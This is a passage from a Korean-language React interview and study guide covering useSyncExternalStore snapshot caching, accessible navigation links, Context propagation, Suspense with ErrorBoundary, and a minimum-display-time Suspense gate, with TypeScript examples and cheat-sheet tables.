   React는 스토어 알림이 올 때마다 `getSnapshot()`을 호출해 직전 반환값과 `Object.is(prevSnapshot, nextSnapshot)`을 검사합니다. 값이 `true`이면 해당 컴포넌트를 리렌더링하지 않고 완전히 건너뜁니다(Bailout). 반대로 **`getSnapshot` 내부에서 아무런 캐싱 없이 매번 `return { isActive, isCurrent }`나 새 배열 `[a, b]`를 생성해 반환하면**, 스토어 데이터가 전혀 안 바뀌었는데도 호출할 때마다 메모리 주소가 달라져 `Object.is`가 영원히 `false`가 되고, React가 "렌더링하는 도중에도 스토어가 무한히 변한다"고 판단해 **`Maximum update depth exceeded` 무한 루프 에러로 앱이 즉시 크래시**합니다.
   따라서 사이드바에 수백 개가 동시에 마운트되는 라우터 `<Link>` 같은 컴포넌트에서는 원시값들을 먼저 계산해 직전 결과와 비교한 뒤, **값이 모두 동일하면 `useRef`에 저장해 둔 직전 튜플(또는 객체) 참조를 그대로 재사용**해야 형제 메뉴 이동 시 나머지 198개 링크의 리렌더링을 0회로 차단할 수 있습니다.

2. **계층형 내비게이션의 시각 활성(`data-status`)과 접근성 현재 페이지(`aria-current="page"`) 분리:**
   `/settings` 아래에 `/settings/privacy`, `/settings/account`가 있는 계층형 메뉴에서 현재 URL이 `/settings/privacy`일 때, 상위 탭인 `/settings`는 시각적으로 하이라이트(`isSectionActive = true`)되어야 자연스럽습니다.
   * 이때 단순 `cur.startsWith('/settings')`만 쓰면 `/settings-legacy` 같은 무관한 경로까지 잘못 매칭되므로 반드시 **세그먼트 경계(`cur.length === target.length || cur[target.length] === '/'`)**까지 검증해야 합니다.
   * 더 중요한 것은 **WAI-ARIA 접근성 명세**입니다. 만약 시각 활성 불리언 하나로 `data-status="active"`와 `aria-current="page"`를 동시에 꽂아버리면, `/settings/privacy` 화면에서 부모 `/settings` 링크와 자식 `/settings/privacy` 링크 **두 곳 모두에 `aria-current="page"`가 붙어 스크린 리더가 현재 페이지를 중복 오독**하는 접근성 결함이 발생합니다. 따라서 조상 섹션 활성 여부와 정확히 일치하는 단일 현재 페이지 여부(`cur === targetPath`)는 별도의 불리언 쌍으로 분리 계산해야 합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
아래 코드는 TanStack Router 등 현대 라우터 라이브러리가 수백 개의 내비게이션 링크를 리렌더 병목과 접근성 위반 없이 구동하는 실제 아키텍처 패턴입니다.

```tsx
import { useRef, useSyncExternalStore, type ReactNode } from 'react';

// [조상 섹션 시각 활성 여부, 정확한 현재 페이지(aria-current) 여부] 읽기 전용 튜플
export type NavLinkSnapshot = readonly [isSectionActive: boolean, isExactCurrentPage: boolean];

const INITIAL_SNAPSHOT: NavLinkSnapshot = [false, false];

export function useNavLinkState(
  subscribeToRouter: (onStoreChange: () => void) => () => void,
  getCurrentPathname: () => string,
  targetPath: string,
): NavLinkSnapshot {
  // 직전 튜플 참조를 기억해 원시값이 같을 때 Object.is(prev, next) === true를 보장하는 캐시 상자
  const prevSnapshotRef = useRef<NavLinkSnapshot>(INITIAL_SNAPSHOT);

  const getSnapshot = (): NavLinkSnapshot => {
    const currentPath = getCurrentPathname();

    // 1. WAI-ARIA aria-current="page"용: 경로 완전 일치 검사
    const isExact = currentPath === targetPath;

    // 2. 시각적 상위 섹션 하이라이트용: 세그먼트('/') 경계를 지키는 접두사 매칭 ('/' 루트는 중복 방지 제외)
    const isAncestorSection =
      targetPath !== '/' &&
      currentPath.startsWith(targetPath) &&
      (currentPath.length === targetPath.length || currentPath[targetPath.length] === '/');

    const nextActive = isExact || isAncestorSection;
    const prev = prevSnapshotRef.current;

    // [핵심 불변식] 두 불리언 원시값이 직전과 같으면 새 배열을 만들지 않고 기존 참조 반환 -> 즉시 Bailout!
    if (prev[0] === nextActive && prev[1] === isExact) {
      return prev;
    }

    const next: NavLinkSnapshot = [nextActive, isExact];
    prevSnapshotRef.current = next;
    return next;
  };

  return useSyncExternalStore(subscribeToRouter, getSnapshot, getSnapshot);
}

// 실제 내비게이션 링크 컴포넌트 적용 예시
export function SidebarNavLink({
  href,
  subscribeToRouter,
  getCurrentPathname,
  children,
}: {
  readonly href: string;
  readonly subscribeToRouter: (cb: () => void) => () => void;
  readonly getCurrentPathname: () => string;
  readonly children: ReactNode;
}) {
  const [isSectionActive, isCurrentPage] = useNavLinkState(
    subscribeToRouter,
    getCurrentPathname,
    href,
  );

  return (
    <a
      href={href}
      data-status={isSectionActive ? 'active' : undefined}
      aria-current={isCurrentPage ? 'page' : undefined}
    >
      {children}
    </a>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 동시성 렌더링 중 외부 스토어 변이로 인한 Tearing을 막는 `useSyncExternalStore`는 `getSnapshot` 반환값을 `Object.is`로 비교하므로 매번 새 객체·배열을 반환하면 무한 루프에 빠지며, 원시값 비교 후 직전 참조를 재사용해 Bailout시키고 계층형 링크에서는 시각적 섹션 활성과 단일 `aria-current="page"`를 분리해야 합니다.
> * **[선택 기준 / 트레이드오프]** 스토어에서 숫자·문자열·불리언 단일 원시값 하나만 뽑아 쓸 때는 별도 `useRef` 없이 바로 반환해도 `Object.is`가 안전하게 성립하지만, 2개 이상의 파생 값을 객체나 튜플로 묶어 반환할 때는 반드시 직전 참조 캐싱 가드를 두어야 합니다.
> * **[실무·코딩 체크리스트]** 경로 접두사 매칭에서 세그먼트 구분자(`currentPath[targetPath.length] === '/'`) 검사를 빼먹으면 `/user` 링크가 `/users-admin` 페이지에서도 활성화되는 라우팅 버그가 발생합니다.

---

### 구획 5 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **이벤트 위임 (`SyntheticEvent`)** | `createRoot`의 `listenToAllSupportedEvents`가 `#root` 루트 컨테이너에 캡처·버블 리스너를 한 번씩 등록하고, 이산 입력(`DiscreteEvent`)을 `SyncLane` 래퍼로 감싸 Fiber 조상 경로를 순회 실행 | 하위 DOM의 네이티브 버블 리스너가 `#root` 도달 전 먼저 실행되어 `stopPropagation()` 호출 시 상위 React `onClick`이 전부 차단되거나, React 핸들러가 `document` 닫기 리스너와 충돌 | 트리 내부 전파는 합성 이벤트(`onClick`, `onPointerDownCapture`)로 통일하고, 바깥 클릭 감지는 `document` 리스너에서 `e.composedPath().includes(boxEl)` 경로 검사 적용 |
| **배칭(`flushSync`)과 메모이제이션** | `createRoot`가 이벤트·`Promise`·`setTimeout` 내 연속 `setState`의 `Lane` 비트를 모아 마이크로태스크에서 1회 배칭(`flushSync`는 동기 Commit 강제); 캐싱 Hook은 `Object.is` 비교 및 `Fiber.memoizedState` 노드 유지 비용 발생 | `React.memo` 없는 자식에 `useCallback`만 넘겨 비교·메모리·GC 지연 손실만 발생하거나, 상태 갱신 직후 DOM `scrollHeight`를 읽어 옛 높이로 오동작(또는 `flushSync` 남발로 배칭 상실) | 일반 갱신은 자동 배칭에 맡기고 DOM 측정 직전만 `flushSync` 사용; `useMemo`·`useCallback`은 `O(N)` 이상 고비용 파생 계산, `React.memo` 자식 Bailout, `deps` 참조 고정 3조건에만 적용 |
| **Fiber Bailout과 `children` 슬롯** | `beginWork`에서 (1) `oldProps === newProps`(또는 `React.memo` 얕은 비교), (2) 구독 `Context` 미변경, (3) 자신의 `lanes` 비어 있음 충족 시 Self Bailout 후 `childLanes`도 비면 `O(1)` 서브트리 종료 | 스크롤 등 고빈도 상태가 무거운 자식 JSX와 한 컴포넌트에 동거해 매 렌더마다 새 `props` 객체가 할당됨으로써 `oldProps === newProps`가 깨져 하위 트리 전체가 강제 리렌더링됨 | `React.memo` 남발보다 고빈도 상태만 별도 Shell 컴포넌트로 격리(State Colocation)하고, 무거운 트리는 외부에서 `children` 슬롯으로 주입해 기본 Bailout 유도 |
| **`Context` 전파와 채널 분할** | `useContext`가 `workInProgress.dependencies`에 구독을 기록하며, `Provider` `value`가 `Object.is` 기준으로 바뀌면 `propagateContextChange`가 구독 Fiber의 `lanes`와 조상 `childLanes`에 비트를 켜 `React.memo`를 관통 | 정적 값(`user`)과 고빈도 값(`isModalOpen`)을 `<Provider value={{ ... }}>` 인라인 객체로 묶어 내려보내면, 무관한 토글마다 참조가 바뀌어 모든 소비자가 `React.memo`를 뚫고 일괄 리렌더링됨 | 변경 빈도별 Context 분리 및 읽기(`StateContext`)·쓰기(`DispatchContext`) 채널 분할, `Provider` 래퍼의 `children` 슬롯 주입(단일 객체 전달이 불가피하면 `useMemo`로 참조 고정) |
| **외부 스토어(`useSyncExternalStore`)** | 타임 슬라이싱 중 외부 스토어 변이로 생기는 Tearing을 막기 위해 `getSnapshot()` 변화를 감지하면 동기 모드로 일관 재렌더하며, 직전 반환값과 `Object.is`가 `true`일 때만 Bailout | `getSnapshot`이 캐싱 없이 매번 새 객체·튜플을 반환해 `Object.is` 불일치로 `Maximum update depth exceeded` 무한 루프 크래시가 나거나, 계층 링크의 `aria-current="page"` 중복 부여로 스크린 리더 오독 발생 | 다중 파생 값 반환 시 `useRef`로 원시 필드를 비교해 동일하면 직전 튜플 참조를 재사용하고, 세그먼트 경계(`cur.length === target.length \|\| cur[target.length] === '/'`) 검증 및 `data-status`와 `aria-current="page"`를 분리 계산 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 하위 DOM에 직접 건 `addEventListener('click', ...)` 안에서 `stopPropagation()`을 호출하면 왜 상위 React `onClick`이 실행되지 않나요?**
>   **A.** React 17+는 개별 DOM 노드가 아니라 `#root` 루트 컨테이너에 합성 이벤트 리스너를 위임하므로, 하위 네이티브 버블 리스너가 `#root` 도달 전 먼저 실행되어 전파를 끊으면 이벤트가 `#root`에 닿지 못해 React 합성 버블 핸들러 전체가 호출되지 않기 때문입니다.
> * **Q. 중간 부모 컴포넌트가 `React.memo`로 감싸져 Bailout되었는데도 `Context` 값이 바뀌면 왜 하위 소비자가 리렌더링되나요?**
>   **A.** `Provider`의 `value`가 `Object.is` 기준으로 변경되면 `propagateContextChange`가 `dependencies`에 해당 Context를 등록한 소비자 Fiber의 `lanes`와 조상 경로의 `childLanes` 비트를 모두 마킹하므로, 중간 `React.memo` 컴포넌트가 자기 함수 실행을 건너뛰더라도 `childLanes` 이정표를 따라 하향 탐색이 이어져 소비자가 리렌더링됩니다.
> * **Q. `useSyncExternalStore`의 `getSnapshot`에서 `{ isActive, isExact }` 같은 새 객체나 튜플을 매번 반환하면 왜 무한 루프가 발생하나요?**
>   **A.** React는 `getSnapshot` 반환값을 `Object.is`로 비교해 스토어 변경 여부를 판정하므로 매 호출마다 새 참조가 반환되면 렌더 도중에도 스토어가 계속 변한다고 판단해 `Maximum update depth exceeded` 에러를 던지며, 따라서 원시 필드 비교 후 값이 같으면 `useRef`에 저장한 직전 참조를 반환해야 합니다.

---

# Part 5. 비동기 렌더링 경계와 Streaming SSR · Selective Hydration (축 5 ~ 6)

## 구획 6. 비동기 렌더링과 장애 격리 경계 (`Suspense` · `Offscreen` · `ErrorBoundary`) (`5.1 → 5.2`)

<a id="suspense-promise-capture-and-error-boundary"></a>
### `5.1` 비동기 페칭 패러다임과 `Suspense` Promise 포착 · `ErrorBoundary` 격리

**인과 도입**
Part 3(`3.1`)에서 배운 `useEffect`와 `useState`만으로도 서버 데이터를 가져올 수는 있습니다. 그러나 모든 컴포넌트가 마운트된 뒤에야 `useEffect` 안에서 `fetch()`를 시작하고 `if (isLoading) return <Spinner/>` 분기를 직접 작성하면, 부모의 네트워크 응답이 끝나야 자식이 마운트되어 자기 요청을 시작하는 연쇄 지연이 터지고 비즈니스 로직과 로딩·에러 분기 코드가 한 함수 안에 뒤엉킵니다. React는 TypeScript의 `throw` 메커니즘을 컴포넌트 트리 경계로 확장한 **`Suspense`**와 **`ErrorBoundary`**를 통해 데이터 대기 상태와 런타임 예외를 선언적으로 분리합니다.

**선행 기저: Fetch-on-Render의 한계와 Render-as-You-Fetch**
비동기 데이터를 UI와 결합하는 방식은 요청 시작 시점에 따라 두 가지 모델로 나뉩니다.
* **Fetch-on-Render (`useEffect` 내부 페칭):** 컴포넌트가 화면에 먼저 마운트되고 페인트까지 끝난 뒤에야 네트워크 요청을 출발시킵니다. 부모 컴포넌트 `<UserPage>`가 유저 정보를 다 받아온 뒤에야 자식 `<UserPosts>`를 렌더링하면, 두 요청이 직렬로 이어지는 **Request Waterfall(네트워크 폭포수 지연)**이 발생합니다.
* **Render-as-You-Fetch (렌더링과 페칭의 병렬화):** 라우트 진입이나 탭 클릭 이벤트 시점에 필요한 API 요청들을 **미리 병렬로 출발**시켜 두고, 컴포넌트는 렌더링 도중 그 리소스 객체를 읽기만 합니다.

**내부 동작과 불변식**
`Suspense`와 `ErrorBoundary`는 JavaScript에서 값을 `throw`하면 콜 스택을 거슬러 올라가 가장 가까운 `catch` 블록이 받는 성질을 Fiber 트리 순회(대수적 효과, Algebraic Effects 모델)에 이식한 구조입니다.

1. **`Suspense`의 Promise(Thenable) 포착과 재개:**
   Render Phase 도중 하위 컴포넌트가 아직 준비되지 않은 데이터를 읽으려 할 때 결과값 대신 **진행 중인 `Promise` 인스턴스를 그대로 `throw`** 합니다. Fiber WorkLoop의 `handleError` 루틴은 `return`(부모) 포인터를 따라 위로 거슬러 올라가며 던져진 값에 `.then` 메서드가 있는지(`typeof value.then === 'function'`, 즉 `Thenable`인지) 검사합니다.
   `Thenable`임이 확인되면 가장 가까운 상위 `<Suspense fallback="{...}">` Fiber에 `DidCapture` 플래그를 세우고, 해당 Promise의 `.then`에 재시도 리스너(`pingSuspendedRoot`)를 등록한 뒤 우선 `fallback` UI 트리를 화면에 커밋합니다. 이후 네트워크 응답이 도착해 Promise가 이행(Fulfill)되면 React가 중단되었던 본래 서브트리를 다시 렌더링해 실제 콘텐츠로 교체합니다.

2. **`ErrorBoundary`의 동기 예외 포착과 백화(White Screen) 방어:**
   반면 던져진 값이 Promise가 아니라 일반 **`Error` 예외 객체**라면, React는 `getDerivedStateFromError` 또는 `componentDidCatch` 정적·인스턴스 메서드가 정의된 가장 가까운 상위 **`ErrorBoundary` 클래스 컴포넌트 Fiber**를 찾아 오류 대체 UI로 전환합니다. (집필 시점(React 19 계열) 기준으로 렌더링 예외를 포착하는 공식 Hook은 없으므로, `ErrorBoundary`는 함수형 프로젝트에서도 유일하게 표준 `class extends Component`로 한 번 작성해 두고 재사용하는 래퍼입니다.) 이 경계가 없으면 말단 위젯 하나에서 터진 `TypeError`가 루트까지 전파되어 앱 전체가 언마운트되는 **화면 백화(White Screen of Death)** 장애로 이어집니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무와 면접에서 반드시 짚어야 할 두 가지 함정이 있습니다.
* **동일 `Suspense` 내부의 형제 Request Waterfall:** `<Suspense>` 하나 안에 `<Profile/>`과 `<Feed/>` 두 형제 컴포넌트를 나란히 두었을 때, 각 컴포넌트가 마운트되는 순간에야 비로소 네트워크 요청을 생성해 `throw`하면 첫 번째 `<Profile/>`이 즉시 `throw`하면서 렌더 루프가 멈추기 때문에 `<Feed/>`는 호출조차 되지 못합니다. 결국 첫 요청이 끝난 뒤에야 두 번째 요청이 출발하는 직렬 Waterfall이 재현되므로, 데이터 요청 자체는 컴포넌트 바깥(라우트 진입점 등)에서 `Promise.all`처럼 동시에 먼저 시작해야 합니다.
* **`ErrorBoundary`가 잡지 못하는 예외 범위:** `ErrorBoundary`는 오직 **Render Phase, 생명주기 메서드, 생성자 내부에서 발생한 동기적 렌더링 에러만 포착**합니다. 사용자가 버튼을 눌렀을 때 실행되는 **`onClick` 이벤트 핸들러 내부 에러나 `setTimeout` 비동기 콜백 에러**는 Fiber 렌더 루프 바깥에서 실행되므로 `ErrorBoundary`가 절대 잡지 못합니다(핸들러 내부에서 `try / catch`로 잡아 에러 상태를 기록해야 함).

```tsx
import { Component, Suspense, useState, type ErrorInfo, type ReactNode } from 'react';

// 1. Suspense 호환 리소스 래퍼 (Render-as-You-Fetch 상태 머신 원리)
export interface SuspenseResource<T> {
  read(): T;
}

export function createResource<T>(fetcher: () => Promise<T>): SuspenseResource<T> {
  let status: 'pending' | 'fulfilled' | 'rejected' = 'pending';
  let data: T;
  let error: unknown;

  // 호출 즉시 네트워크 요청을 먼저 출발시킴 (컴포넌트 렌더링을 기다리지 않음)
  const suspender = fetcher().then(
    (resolved) => {
      status = 'fulfilled';
      data = resolved;
    },
    (err) => {
      status = 'rejected';
      error = err;
    },
  );

  return {
    read(): T {
      if (status === 'pending') throw suspender; // 상위 <Suspense>가 포착해 fallback 표시
      if (status === 'rejected') throw error;    // 상위 <ErrorBoundary>가 포착해 에러 UI 표시
      return data;
    },
  };
}

// 2. 재사용 가능한 표준 ErrorBoundary (렌더링 동기 예외 격리 경계)
interface ErrorBoundaryProps {
  readonly fallback: (error: Error, reset: () => void) => ReactNode;
  readonly children: ReactNode;
}

interface ErrorBoundaryState {
  readonly error: Error | null;
}

export class ErrorBoundary extends Component<ErrorBoundaryProps, ErrorBoundaryState> {
  override state: ErrorBoundaryState = { error: null };

  static getDerivedStateFromError(error: Error): ErrorBoundaryState {
    // 하위 렌더링 중 Error가 throw되면 다음 렌더에서 fallback UI를 그리도록 상태 전환
    return { error };
  }

  override componentDidCatch(error: Error, info: ErrorInfo): void {
    // 실무 모니터링(Sentry 등)으로 컴포넌트 스택 전송
    console.error('Captured by ErrorBoundary:', error, info.componentStack);
  }

  private handleReset = () => {
    this.setState({ error: null });
  };

  override render() {
    if (this.state.error !== null) {
      return this.props.fallback(this.state.error, this.handleReset);
    }
    return this.props.children;
  }
}

// 3. 병렬 프리페치 + 선언적 경계 조합 (Waterfall 차단 및 이벤트 에러 별도 처리)
interface UserSummary { readonly name: string }
interface PostItem { readonly id: string; readonly title: string }

export function startDashboardResources(userId: string) {
  // 두 네트워크 요청이 직렬 대기 없이 동시에 출발함!
  return {
    userResource: createResource<UserSummary>(() =>
      fetch(`/api/users/${encodeURIComponent(userId)}`).then((r) => r.json()),
    ),
    postsResource: createResource<readonly PostItem[]>(() =>
      fetch(`/api/users/${encodeURIComponent(userId)}/posts`).then((r) => r.json()),
    ),
  };
}

export function DashboardSection({
  resources,
}: {
  readonly resources: ReturnType<typeof startDashboardResources>;
}) {
  const [actionError, setActionError] = useState<string | null>(null);

  async function handleExportClick() {
    // onClick 비동기 에러는 ErrorBoundary가 잡지 못하므로 반드시 직접 try/catch 처리
    try {
      setActionError(null);
      const res = await fetch('/api/export', { method: 'POST' });
      if (!res.ok) throw new Error('내보내기 실패');
    } catch (e) {
      setActionError(e instanceof Error ? e.message : '알 수 없는 오류');
    }
  }

  return (
    <ErrorBoundary fallback={(err, reset) => <div>로드 실패: {err.message} <button type="button" onClick={reset}>재시도</button></div>}>
      <Suspense fallback={<p>대시보드 불러오는 중...</p>}>
        <ProfilePane resource={resources.userResource} />
        <PostsPane resource={resources.postsResource} />
      </Suspense>
      <button type="button" onClick={handleExportClick}>데이터 내보내기</button>
      {actionError && <p role="alert">{actionError}</p>}
    </ErrorBoundary>
  );
}

function ProfilePane({ resource }: { readonly resource: SuspenseResource<UserSummary> }) {
  const user = resource.read(); // 로딩·에러 if문 없이 성공 데이터만 선언적으로 소비
  return <h2>{user.name}</h2>;
}

function PostsPane({ resource }: { readonly resource: SuspenseResource<readonly PostItem[]> }) {
  const posts = resource.read();
  return <ul>{posts.map((p) => <li key={p.id}>{p.title}</li>)}</ul>;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 렌더링 도중 컴포넌트가 `Promise`를 `throw`하면 가장 가까운 상위 `Suspense`가 포착해 `fallback`을 먼저 커밋한 뒤 이행 시 재렌더링하며, 일반 `Error`가 `throw`되면 가장 가까운 `ErrorBoundary`가 포착해 전체 화면 백화를 격리합니다.
> * **[선택 기준 / 트레이드오프]** 하나의 `Suspense`로 묶으면 모든 데이터가 모일 때까지 함께 전환되고 각 위젯을 개별 `Suspense`로 감싸면 준비된 순서대로 점진 노출되나, 어느 쪽이든 요청 시작 자체는 렌더 이전에 병렬화(Render-as-You-Fetch)해야 Request Waterfall을 피할 수 있습니다.
> * **[실무·코딩 체크리스트]** `ErrorBoundary`는 렌더링 단계 동기 예외만 잡으므로, 이벤트 핸들러(`onClick`)나 비동기 콜백 내부의 예외를 `ErrorBoundary`로 보내고 싶다면 상태에 에러를 저장해 다음 Render 본문에서 재던지기(`if (err) throw err`)하거나 별도 에러 토스트로 처리합니다.

---

<a id="suspense-offscreen-asymmetry-and-delay-gate"></a>
### `5.2` `Suspense` Primary(`Offscreen`)와 Fallback의 언마운트 비대칭성 및 최소 노출 게이트

**인과 도입**
`Suspense`를 실무에 바로 투입하면 UX 품질을 떨어뜨리는 미세한 타이밍 문제가 발생합니다. 네트워크가 애매하게 빨라 120ms 만에 응답이 오면, 로딩 스켈레톤(`fallback`)이 화면에 떴다가 **0.1초 만에 번쩍하고 사라지는 시각적 깜빡임(Skeleton Flash)**이 생깁니다. 이를 막기 위해 "스켈레톤이 일단 화면에 노출되었다면 최소 300ms(`minDurationMs`) 동안은 유지한다"는 컴포넌트를 라이브 코딩이나 디자인 시스템 과제로 구현하려 할 때, `Suspense` 내부의 두 서브트리 생명주기 비대칭성을 모르면 절대 구현에 성공할 수 없습니다.

**내부 동작과 불변식**
`<Suspense fallback={<Skeleton/>}>{children}</Suspense>` 내부에서 React Fiber는 실제 콘텐츠인 **Primary 서브트리(`children`)**와 대체 UI인 **Fallback 서브트리(`<Skeleton/>`)**를 전혀 다른 방식으로 다룹니다.

1. **Primary 서브트리 (`OffscreenComponent` 보존):** 이미 마운트되어 있던 Primary 트리가 재요청 등으로 다시 일시 중단(Suspend)되면, React는 기존 Primary Fiber와 그 내부 `useState` 상태를 파괴하지 않고 내부 `OffscreenComponent`(`display: none`과 유사한 숨김 컨테이너) 안에 살려둔 채 화면에서만 가립니다.
2. **Fallback 서브트리 (즉시 파괴 비대칭성):** 반대로 **Fallback 트리는 Primary 내부의 모든 Promise가 해결되는 그 즉시 Commit Phase의 `commitDeletionEffects`에 의해 지체 없이 언마운트(완전 삭제)**됩니다.

이 비대칭성이 뜻하는 바는 결정적입니다. **Fallback 컴포넌트 내부에서 `setTimeout`을 아무리 돌려봤자 Primary의 데이터 Promise가 풀리는 순간 Fallback 자신은 즉시 강제 삭제되므로 스스로의 언마운트를 절대 늦출 수 없습니다**.

따라서 최소 노출 시간(`minDurationMs`) 게이트를 올바르게 작동시키려면 역할 분담을 반대로 설계해야 합니다.
* **노출 시각 기록(`FallbackTracker`):** Fallback이 실제로 화면 DOM에 커밋된 정확한 시각(`shownAt`)을 Fallback 내부의 **`useLayoutEffect`**에서 기록합니다. (만약 데이터가 아주 빨리 도착해 Fallback이 아예 커밋된 적이 없는 Fast-path라면 `shownAt === null`로 남아 추가 지연 `0ms`로 즉시 통과됩니다.)
* **언마운트 저지 게이트(`MinGate`):** Primary 영역의 `{children}` 바로 뒤 **형제 슬롯**에 보이지 않는 게이트 컴포넌트를 배치합니다. 데이터 Promise가 해결되어 React가 Primary를 커밋하려고 `MinGate`를 렌더링할 때, `shownAt + minDurationMs - Date.now() > 0`으로 아직 최소 유지 시간이 남았다면 **남은 시간(`remain`)만큼 대기하는 캐시된 타이머 Promise를 추가로 `throw`** 하여 `Suspense` 경계를 계속 열린 채로 붙잡아 둡니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
이 패턴을 구현할 때 다음 3가지 동시성·SSR 함정을 반드시 함께 방어해야 합니다.
1. **Render 본문 변이 금지:** `shownAt = Date.now()` 기록이나 초기화를 Render Phase 본문에 작성하면 동시성 렌더링 중단·폐기나 `<StrictMode>` 이중 호출 시 타이밍 상태가 오염되므로 반드시 Commit 단계인 `useLayoutEffect` 안에서만 기록·초기화합니다.
2. **SSR 스트리밍 블로킹 방지:** 서버 렌더링(SSR) 환경에서 게이트가 타이머 Promise를 던져버리면 서버 응답 스트림이 불필요하게 묶여버립니다. 서버에서는 `useLayoutEffect`가 실행되지 않아 `shownAt`이 항상 `null`로 유지된다는 성질을 이용하면 서버에서는 게이트가 100% 무정지 통과됩니다.
3. **동일 목표 시각 Promise 캐싱:** 리렌더가 일어날 때마다 매번 `new Promise(...)`를 새로 만들어 `throw`하면 타이머와 React 내부 Wakeable 리스너가 중복 누적되며 무한 대기 루프에 빠질 수 있으므로, 동일 목표 시각(`until`)에 대해서는 **단일 Promise 인스턴스를 캐싱해 재사용**하고 언마운트 시 `clearTimeout`으로 정리해야 합니다.

```tsx
import { Suspense, useLayoutEffect, useMemo, type ReactNode } from 'react';

interface MinDurationGateController {
  markFallbackShown(): void;
  reset(): void;
  throwIfRemaining(): void;
}

// 최소 노출 시간 제어 상태 머신 (Toss Suspensive 등 실무 라이브러리 핵심 원리)
function createMinDurationController(minDurationMs: number): MinDurationGateController {
  let shownAt: number | null = null;
  let cachedWait: {
    until: number;
    promise: Promise<void>;
    timerId: ReturnType<typeof setTimeout>;
  } | null = null;

  function clearCachedTimer() {
    if (cachedWait !== null) {
      clearTimeout(cachedWait.timerId);
      cachedWait = null;
    }
  }

  return {
    markFallbackShown() {
      if (shownAt === null) {
        shownAt = Date.now();
      }
    },
    reset() {
      shownAt = null;
      clearCachedTimer();
    },
    throwIfRemaining() {
      // Fast-path 또는 SSR 환경: Fallback이 실제 화면에 커밋된 적이 없으면 지연 없이 즉시 통과
      if (shownAt === null || minDurationMs <= 0) return;

      const until = shownAt + minDurationMs;
      const remainMs = until - Date.now();
      if (remainMs <= 0) return;

      // 리렌더 시 타이머/Wakeable 누적을 막기 위해 동일 until 목표 시각의 Promise 재사용
      if (cachedWait === null || cachedWait.until !== until) {
        clearCachedTimer();
        let timerId!: ReturnType<typeof setTimeout>;
        const promise = new Promise<void>((resolve) => {
          timerId = setTimeout(resolve, remainMs);
        });
        cachedWait = { until, promise, timerId };
      }

      // Primary 형제 슬롯에서 남은 시간만큼 Promise를 던져 Fallback 언마운트를 지연시킴
      throw cachedWait.promise;
    },
  };
}

export interface StableSuspenseProps {
  readonly minDurationMs: number;
  readonly fallback: ReactNode;
  readonly children: ReactNode;
}

export function StableSuspense({ minDurationMs, fallback, children }: StableSuspenseProps) {
  const controller = useMemo(
    () => createMinDurationController(minDurationMs),
    [minDurationMs],
  );

  return (
    <Suspense
      fallback={
        <FallbackCommitTracker
          onShown={controller.markFallbackShown}
          onDispose={controller.reset}
        >
          {fallback}
        </FallbackCommitTracker>
      }
    >
      {children}
      <PrimaryMinDurationGate
        checkGate={controller.throwIfRemaining}
        onPrimaryCommit={controller.reset}
      />
    </Suspense>
  );
}

function FallbackCommitTracker({
  onShown,
  onDispose,
  children,
}: {
  readonly onShown: () => void;
  readonly onDispose: () => void;
  readonly children: ReactNode;
}) {
  // 실제 Fallback DOM이 화면에 커밋되는 시점에만 시각 기록 (SSR 미실행 보장)
  useLayoutEffect(() => {
    onShown();
    return () => onDispose();
  }, [onShown, onDispose]);

  return <>{children}</>;
}

function PrimaryMinDurationGate({
  checkGate,
  onPrimaryCommit,
}: {
  readonly checkGate: () => void;
  readonly onPrimaryCommit: () => void;
}) {
  // children의 모든 데이터 Promise가 풀린 직후 평가됨 -> 남은 시간이 있으면 여기서 추가 Suspend!
  checkGate();

  useLayoutEffect(() => {
    onPrimaryCommit();
  });

  return null;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `Suspense`는 Primary 서브트리 내부의 Promise가 모두 해결되는 즉시 Fallback Fiber를 삭제하므로 Fallback 자체 타이머로는 언마운트를 막을 수 없으며, Fallback의 `useLayoutEffect`에서 커밋 시각을 기록하고 Primary 형제 슬롯의 게이트 컴포넌트가 남은 시간만큼 캐시된 타이머 Promise를 `throw`해야 최소 노출 시간을 보장할 수 있습니다.
> * **[선택 기준 / 트레이드오프]** 초기 노출 지연(`delayMs`, 빠른 응답 시 스켈레톤 아예 숨김)과 최소 유지 시간(`minDurationMs`, 일단 뜬 스켈레톤의 번쩍임 방지)을 결합하면 체감 안정성이 크게 높아지지만, `minDurationMs`를 500ms 이상 과도하게 잡으면 실제 데이터 표시가 인위적으로 늦어집니다.
> * **[실무·코딩 체크리스트]** Render Phase에서 Promise를 `throw`하는 커스텀 컴포넌트를 작성할 때는 매 렌더마다 새 Promise를 생성하지 않도록 반드시 외부 컨트롤러나 참조 캐시에 Promise 인스턴스를 고정해야 합니다.

### 구획 6 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **비동기 페칭과 `Suspense` 포착** | Render Phase에서 미완성 리소스가 `Thenable`(`Promise`)을 `throw`하면 `handleError`가 부모 포인터를 타고 올라가 가장 가까운 `Suspense`에 `DidCapture`를 세우고 `.then(pingSuspendedRoot)`로 재개를 예약 | `useEffect` 기반 Fetch-on-Render나 동일 `Suspense` 내부 형제 컴포넌트의 렌더 중 지연 요청 시작 시, 첫 번째 `throw`로 루프가 멈춰 뒤쪽 형제 요청이 출발조차 못하는 직렬 Request Waterfall 발생 | 라우트 진입점 등 컴포넌트 렌더링 이전에 필요한 리소스를 병렬로 먼저 출발(Render-as-You-Fetch)시켜 두고 컴포넌트는 `read()` 소비만 수행 |
